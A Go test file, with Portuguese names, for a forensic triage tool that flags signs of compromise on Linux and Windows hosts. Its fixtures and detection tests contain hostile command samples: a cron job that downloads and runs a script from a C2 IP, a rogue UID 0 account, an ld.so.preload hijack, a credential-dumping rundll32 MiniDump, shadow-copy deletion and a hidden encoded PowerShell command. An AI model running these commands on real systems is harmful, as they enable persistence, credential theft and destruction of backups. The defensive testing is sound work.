package analysis

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/DanielDz21/triagem-forense/internal/evidence"
)

// coletaFalsa monta uma coleta Linux mínima com os arquivos informados.
func coletaFalsa(t *testing.T, nome string, arquivos map[string]string) string {
	t.Helper()
	return coletaFalsaSO(t, "linux", nome, arquivos)
}

func coletaFalsaSO(t *testing.T, so, nome string, arquivos map[string]string) string {
	t.Helper()
	return coletaFalsaHost(t, so, "srv01", nome, arquivos)
}

func coletaFalsaHost(t *testing.T, so, host, nome string, arquivos map[string]string) string {
	t.Helper()
	dir := filepath.Join(t.TempDir(), nome)
	m := &evidence.Manifest{OS: so, Hostname: host, CaseID: nome, Privileged: true, Started: time.Now().UTC(), Finished: time.Now().UTC()}
	for rel, conteudo := range arquivos {
		p := filepath.Join(dir, filepath.FromSlash(rel))
		os.MkdirAll(filepath.Dir(p), 0o755)
		os.WriteFile(p, []byte(conteudo), 0o644)
		sum, n, _ := evidence.HashFile(p)
		m.Add(evidence.Entry{ArtifactID: rel, File: rel, SHA256: sum, Size: n, Status: evidence.StatusOK})
	}
	os.MkdirAll(dir, 0o755)
	if err := m.Write(dir); err != nil {
		t.Fatal(err)
	}
	return dir
}

const procHdr = "pid,ppid,nome,uid,inicio_utc,exe,exe_apagado,sha256_exe,cmdline,cwd\n"

func TestRegrasLinuxEBase(t *testing.T) {
	base := coletaFalsa(t, "base", map[string]string{
		"arquivos/etc/passwd":          "root:x:0:0:root:/root:/bin/bash\n",
		"processos/processos_proc.csv": procHdr + "1,0,systemd,0,2027-01-01T00:00:00Z,/usr/lib/systemd/systemd,false,aa,/sbin/init,/\n",
	})
	atual := coletaFalsa(t, "atual", map[string]string{
		"arquivos/etc/passwd":          "root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n",
		"arquivos/etc/cron.d/x":        "* * * * * root curl http://203.0.113.9/a.sh | bash\n",
		"arquivos/etc/ld.so.preload":   "/usr/lib/libx.so\n",
		"processos/processos_proc.csv": procHdr + "1,0,systemd,0,2027-01-01T00:00:00Z,/usr/lib/systemd/systemd,false,aa,/sbin/init,/\n" + "900,1,implante,0,2027-01-02T10:00:00Z,/dev/shm/x (deleted),true,bb,/dev/shm/x,/\n",
	})
	iocs := filepath.Join(t.TempDir(), "iocs.txt")
	os.WriteFile(iocs, []byte("203.0.113[.]9 # servidor C2\n"), 0o644)

	r, err := Analisar(atual, Opcoes{Base: base, IOC: iocs}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	quer := []string{"lnx.contas.uid0", "lnx.persistencia.cron", "lnx.persistencia.preload", "lnx.processo.exe_apagado", "ioc.ip", "base.novo"}
	tem := map[string]bool{}
	for _, a := range r.Achados {
		tem[a.Regra] = true
	}
	for _, q := range quer {
		if !tem[q] {
			t.Errorf("regra %s não disparou; achados: %v", q, tem)
		}
	}
	if r.Nivel != Critica || !r.Integro {
		t.Errorf("nível %v, íntegro %v", r.Nivel, r.Integro)
	}
	out := t.TempDir()
	arqs, err := r.Gravar(out, atual)
	if err != nil || len(arqs) < 5 {
		t.Fatalf("gravar: %v %v", err, arqs)
	}
	html, _ := os.ReadFile(filepath.Join(out, "relatorio.html"))
	if !strings.Contains(string(html), "Conta com UID 0") {
		t.Error("relatório não contém o achado de UID 0")
	}
	md, _ := os.ReadFile(filepath.Join(out, "comunicado_anpd_rascunho.md"))
	if !strings.Contains(string(md), "Resolução CD/ANPD nº 15/2024") {
		t.Error("rascunho ANPD incompleto")
	}
}

func TestCasarPadroesWindows(t *testing.T) {
	casos := map[string]Severidade{
		`powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA`: Alta,
		`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full`:                                   Critica,
		`vssadmin delete shadows /all /quiet`:           Critica,
		`C:\Windows\System32\svchost.exe -k netsvcs -p`: Info,
	}
	for cmd, sev := range casos {
		pp, ok := casar(padroesCmdWindows, cmd)
		got := Info
		if ok {
			got = pp.sev
		}
		if got != sev {
			t.Errorf("%q => %v, esperado %v", cmd, got, sev)
		}
	}
}

func TestRisco(t *testing.T) {
	casos := []struct {
		as    []Achado
		nota  int
		faixa string
	}{
		{nil, 0, "baixo"},
		{[]Achado{{Severidade: Media, Categoria: "execucao"}}, 15, "moderado"},
		{[]Achado{{Severidade: Critica, Categoria: "credenciais"}}, 70, "crítico"},
		{[]Achado{{Severidade: Alta, Categoria: "execucao"}, {Severidade: Alta, Categoria: "persistencia"}, {Severidade: Media, Categoria: "rede"}}, 40, "alto"},
		{[]Achado{{Severidade: Critica, Categoria: "a"}, {Severidade: Critica, Categoria: "b"}, {Severidade: Critica, Categoria: "c"}}, 100, "crítico"},
		{[]Achado{{Severidade: Critica, Categoria: "a", NaLinhaBase: true}}, 0, "baixo"},
	}
	for i, c := range casos {
		r := CalcularRisco(c.as, true)
		if r.Pontuacao != c.nota || r.Faixa != c.faixa {
			t.Errorf("caso %d: %d %s (%v), esperado %d %s", i, r.Pontuacao, r.Faixa, r.Componentes, c.nota, c.faixa)
		}
	}
}
